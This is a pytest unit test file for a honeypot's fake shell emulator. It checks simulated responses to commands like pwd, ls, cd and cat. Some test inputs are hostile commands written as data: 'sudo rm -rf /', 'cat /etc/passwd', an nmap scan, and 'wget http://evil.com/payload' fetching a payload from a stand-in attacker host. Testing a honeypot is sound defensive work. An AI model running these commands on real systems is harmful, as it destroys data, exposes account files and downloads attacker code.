# tests/unit/test_shell.py
import pytest
from src.honeypot.shell import FakeShell
from src.honeypot.filesystem import FakeFilesystem
from src.honeypot.datagen import FakeDataGen


@pytest.fixture
def shell():
    return FakeShell(FakeFilesystem(FakeDataGen()))


def test_pwd_default_cwd(shell):
    response, matched = shell.handle("pwd")
    assert response == "/root"
    assert matched == "pwd"


def test_ls_root(shell):
    response, matched = shell.handle("ls /")
    assert "etc" in response
    assert "home" in response
    assert matched == "ls"


def test_ls_default_cwd(shell):
    response, matched = shell.handle("ls")
    assert matched == "ls"
    assert ".ssh" in response  # /root always contains .ssh


def test_cd_changes_cwd(shell):
    shell.handle("cd /etc")
    response, _ = shell.handle("pwd")
    assert response == "/etc"


def test_cd_relative_path(shell):
    shell.handle("cd /home")
    shell.handle("cd ubuntu")
    response, _ = shell.handle("pwd")
    assert response == "/home/ubuntu"


def test_cd_no_args_returns_root(shell):
    shell.handle("cd /etc")
    shell.handle("cd")
    response, _ = shell.handle("pwd")
    assert response == "/root"


def test_cat_etc_passwd(shell):
    response, matched = shell.handle("cat /etc/passwd")
    assert "root:x:0:0" in response
    assert matched == "cat"


def test_cat_no_args(shell):
    response, matched = shell.handle("cat")
    assert "missing" in response.lower() or "operand" in response.lower()
    assert matched == "cat"


def test_whoami(shell):
    response, matched = shell.handle("whoami")
    assert response == "root"
    assert matched == "whoami"


def test_id_command(shell):
    response, matched = shell.handle("id")
    assert "uid=0" in response
    assert matched == "id"


def test_uname(shell):
    response, matched = shell.handle("uname")
    assert "Linux" in response
    assert matched == "uname"


def test_echo(shell):
    response, matched = shell.handle("echo hello world")
    assert response == "hello world"
    assert matched == "echo"


def test_history(shell):
    response, matched = shell.handle("history")
    assert len(response) > 0
    assert matched == "history"


def test_sudo(shell):
    response, matched = shell.handle("sudo rm -rf /")
    assert "reported" in response.lower()
    assert matched == "sudo"


def test_unknown_command(shell):
    response, matched = shell.handle("nmap -sV 10.0.0.1")
    assert "command not found" in response
    assert matched is None


def test_empty_input(shell):
    response, matched = shell.handle("")
    assert response == ""
    assert matched is None


def test_wget_fails_gracefully(shell):
    response, matched = shell.handle("wget http://evil.com/payload")
    assert matched == "wget"
    assert len(response) > 0


def test_cd_dotdot_rejected(shell):
    shell.handle("cd /home/ubuntu")
    response, matched = shell.handle("cd ..")
    assert "No such file or directory" in response
    assert matched == "cd"
    # cwd should be unchanged
    pwd, _ = shell.handle("pwd")
    assert pwd == "/home/ubuntu"


def test_cat_with_flags(shell):
    response, matched = shell.handle("cat -n /etc/passwd")
    assert "root:x:0:0" in response  # flag skipped, file read correctly
    assert matched == "cat"


def test_wget_strips_scheme(shell):
    response, _ = shell.handle("wget http://evil.com/payload")
    assert "evil.com" in response
    assert "http://" not in response
